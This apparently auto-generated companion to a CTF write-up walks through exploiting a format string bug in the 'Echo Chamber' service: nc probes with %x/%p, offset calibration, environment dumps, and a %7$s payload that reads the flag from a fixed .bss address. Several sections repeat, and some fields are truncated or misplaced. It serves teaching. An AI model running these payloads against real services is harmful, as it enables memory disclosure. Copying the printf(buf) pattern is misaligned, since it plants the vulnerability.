# Echo Chamber — Full Detailed Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7CDBCD9AA1C058D8`
> Repository: DHRUV-MULANI/zero-trace-ctf-writeups
> Original path: Echo_Chamber_Writeup.md
> Source: https://github.com/DHRUV-MULANI/zero-trace-ctf-writeups/blob/1d1ac62c4855690109197871d1eea9d5e4b35b71/Echo_Chamber_Writeup.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Unknown
**Difficulty:** 

## Description

The service is a tiny non-PIE ELF that reads a line into a 256-byte buffer and then passes that buffer directly to printf() as the format string: Because the format string is the user's line, %p leaks the stack and %s with a controlled argument gives an arbitrary read. The binary also contains the literal path flag.txt and reads that file into a global buffer in .bss at the fixed address 0x4040a0 (non-PIE, no ASLR for the binary image). The exploit is therefore a one-liner: place 0x4040a0 in an argument slot and print it with %s. Result: Flag:

## Concept

Reproduce the documented solution for Echo Chamber — Full Detailed Writeup and recover the flag.

## Objective

Reproduce the documented solution for Echo Chamber — Full Detailed Writeup and recover the flag.

## Prerequisites

- The challenge says the secret is loaded "into memory" each morning. A common pattern is an environment variable or argv, so the pointers at offsets 69–82 were dereferenced with %N$s. This dumped the whole environment, but there was no secret, no flag, and no interesting variable. Approach change #1: stop looking at the environment. The secret must be in a file or a global buffer, and the only way

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 5/5 snippets parsed; none executed.

## Indicators

- 0. TL;DR
- 0. TL;DR (command 2)
- 1. Initial Recon
- 1.1 Is the target reachable?

## Tools

netcat, python, file

## Phases

### analysis: 0. TL;DR

The service is a tiny non-PIE ELF that reads a line into a 256-byte buffer and then passes that buffer directly to printf() as the format string: Because the format string is the user's line, %p leaks the stack and %s with a controlled argument gives an arbitrary read. The binary also contains the literal path flag.txt and reads that file into a global buffer in .bss at the fixed address 0x4040a0 (non-PIE, no ASLR for the binary image). The exploit is therefore a one-liner: place 0x4040a0 in an

```c
printf("me > ");
printf(buf);          // <- format string bug
putchar('\n');
```

**Expected:** me > 
...

### analysis: 0. TL;DR (command 2)

The service is a tiny non-PIE ELF that reads a line into a 256-byte buffer and then passes that buffer directly to printf() as the format string: Because the format string is the user's line, %p leaks the stack and %s with a controlled argument gives an arbitrary read. The binary also contains the literal path flag.txt and reads that file into a global buffer in .bss at the fixed address 0x4040a0 (non-PIE, no ASLR for the binary image). The exploit is therefore a one-liner: place 0x4040a0 in an

```python
payload = b"%7$sAAAA" + p64(0x4040a0)
```

**Expected:** me > 
...

### recon: 1. Initial Recon

The challenge directory contained only the VPN profile: No binary, source, or handout. The target was a raw TCP service.

**Expected:** Echo_Chamber/
└── hacklido-user1417.ovpn

### analysis: 1.1 Is the target reachable?

After connecting the VPN, the first check was a bare TCP connect: So yes — once the VPN was up, the target was reachable and the challenge was solvable. The previous problem was not the challenge itself, it was network reachability.

```bash
timeout 5 bash -c 'cat  /dev/tcp/{target_ip}/1341' \
  && echo "PORT OPEN" || echo "PORT CLOSED/FILTERED"
```

**Expected:** PORT OPEN

### analysis: 1.2 First interaction

Sending hello: The you> is the prompt and me > is added by the program before it prints the user's line. The connection stays open and asks for more input, so this is a loop, not a one-shot service.

```bash
nc {target_ip} 1341
```

**Expected:** ==============================
   Echo Chamber  (easy)       
   say something, I'll echo.  
==============================
you>
...
you> me > hello
you>

### analysis: 2.1 First probe: `%x`

The %x specifiers were interpreted. This is a format string vulnerability, not a simple puts(buf) echo.

```bash
printf '%%x.%%x.%%x.%%x.%%x.%%x.%%x.%%x\n' | nc {target_ip} 1341
```

**Expected:** you> me > 4fec5640.{target_ip}.252e7825.2e78252e.78252e78
you>

### analysis: 2.2 Second probe: `%p`

Sending %p repeatedly exposed the classic argument layout: The first argument is a stack pointer, then (nil), then 0x5, and from offset 6 onward the output is just our own format string read back as 8-byte qwords (0x70252e70252e7025 is "%p.%p..." in little-endian).

**Expected:** me > 0x7ffd66fd9e20.(nil).(nil).0x5.0x5.0x70252e70252e7025...

### exfiltration: 2.3 First failed dump: one giant format string

The first instinct was to dump many arguments at once: That produced a confusing, mangled response: At the time this looked like the offset of the input buffer had jumped from 6 to 45, which made no sense. This was the first wrong turn. The real cause was the program's 256-byte input limit: the long line was truncated, and the remaining bytes were processed as a *second* line. The you> me > .72= in the middle of the output was the second read, not a shifted stack frame. Lesson learned: keep each

**Expected:** 40=%40p.41=%41p.42=%42p. ...
...
me > 40=0x7ffce32f0910.41=(nil)....71=0x2e703636253d3636you> me > .72=...

### analysis: 3. Calibrating the Argument Offsets

To find exactly which %N$ index maps to the start of our buffer, a known marker was placed at the beginning of the input: Output: 0x4242424241414141 is AAAABBBB, so: Then a short-payload scan of %N$p for N = 9..300 was done (one short line per request, same connection). The interesting non-zero offsets were: The code addresses (0x4012ee, 0x401110, ...) proved the binary is non-PIE: it is mapped at a fixed base of 0x400000.

**Expected:** AAAABBBB1:%1$p.2:%2$p.3:%3$p...19:%19$p
...
me > AAAABBBB1:0x7ffcf09cd190.2:(nil).3:(nil).4:0x5.5:0x5.
    6:0x4242424241414141.7:0x322e702431253a31...
...
39   0x70e274158083        heap/libc pointer
41   0x7ffefc700448        stack pointer
42   0x17431c7a0           heap-ish value
43   0x4012ee              code address (main)
44   0x4013b0              code address
46   0x401110              code address
47   0x7ffefc700440        stack pointer
56   0x7ffefc700448        stack pointer
57   0x7ffefc700458        stack pointer
58   0x70e27435a190        heap pointer
61   0x401110              code address
62   0x7ffefc700440        stack pointer
65   0x40113e              code address
69   0x7ffefc700eb6        pointer to "./echo"
71   0x7ffefc700ebd        pointer to "HOSTNAME=..."
72   0x7ffefc700ed3        pointer to "SOCAT_PEERADDR=..."
...
82   0x7ffefc700fd6        pointer to "SOCAT_PID=..."
86   0x7ffefc7a7000        vDSO ELF header
102  0x70e27432b000        heap/mmap pointer

### analysis: 4. Failed Hypothesis: Is the Secret in the Environment?

The challenge says the secret is loaded "into memory" each morning. A common pattern is an environment variable or argv, so the pointers at offsets 69–82 were dereferenced with %N$s. This dumped the whole environment, but there was no secret, no flag, and no interesting variable. Approach change #1: stop looking at the environment. The secret must be in a file or a global buffer, and the only way to get it is to turn the format string into a real arbitrary read.

**Expected:** 69 => './echo'
71 => 'HOSTNAME=a844abac84a1'
72 => 'SOCAT_PEERADDR={target_ip}'
73 => 'HOME=/home/ctf'
74 => 'OLDPWD=/home/ctf'
75 => 'SOCAT_PEERPORT=55784'
76 => 'SOCAT_SOCKADDR={target_ip}'
77 => 'SOCAT_VERSION={target_ip}'
78 => 'SOCAT_SOCKPORT=1341'
79 => 'PATH=/usr/local/sbin:...'
80 => 'DEBIAN_FRONTEND=noninteractive'
81 => 'PWD='
82 => 'SOCAT_PID=38'
83 => 'SOCAT_PPID=11'

### analysis: 5.1 The formula

The buffer starts at argument index 6: So an address placed at byte position 8 of the buffer is argument 7:

```python
payload = b"%7$sAAAA" + p64(address)
#          ^^^^^^^^  ^^^^^  ^^^^^^^^^^^
#          format    pad    address at position 8 -> arg 7
```

**Expected:** arg_index(address at position P) = 6 + (P / 8)

### exfiltration: 6. Failed Attempt: Dumping the Binary One Byte at a Time

The next goal was to dump the binary and find where flag.txt is read. A first dumper was written that: 1. Opened a fresh connection per %s read. 2. Appended a unique marker \x01MK\x02 after the format spec so the raw string could be separated from the literal padding. 3. Advanced past each terminating null to reconstruct binary bytes. It timed out. The reason: the service waits about 1 second per echoed line. Measured round-trip times: So a one-byte-per-request or one-string-per-request dumper i

**Expected:** prompt wait 1.010
b'hi'    0.9971
b'%p'    0.9757
b'%7$p'  2.0796

## Lessons Learned

- A format string is an arbitrary read primitive once you can place a
- Matches at the start of the buffer (AAAABBBB → 0x4242424241414141)
- Respect the program's read size. A 256-byte buffer silently truncates
- Non-PIE binaries have fixed data addresses. If the secret is in .bss,
- Service timing matters. At ~1 request/second, one-string-at-a-time dumping
- Dereferencing unmapped memory kills the process. Scanning must stay inside

## Source

- Repository: `DHRUV-MULANI/zero-trace-ctf-writeups`
- Path: `Echo_Chamber_Writeup.md`
- Commit: `1d1ac62c4855690109197871d1eea9d5e4b35b71`
- URL: https://github.com/DHRUV-MULANI/zero-trace-ctf-writeups/blob/1d1ac62c4855690109197871d1eea9d5e4b35b71/Echo_Chamber_Writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
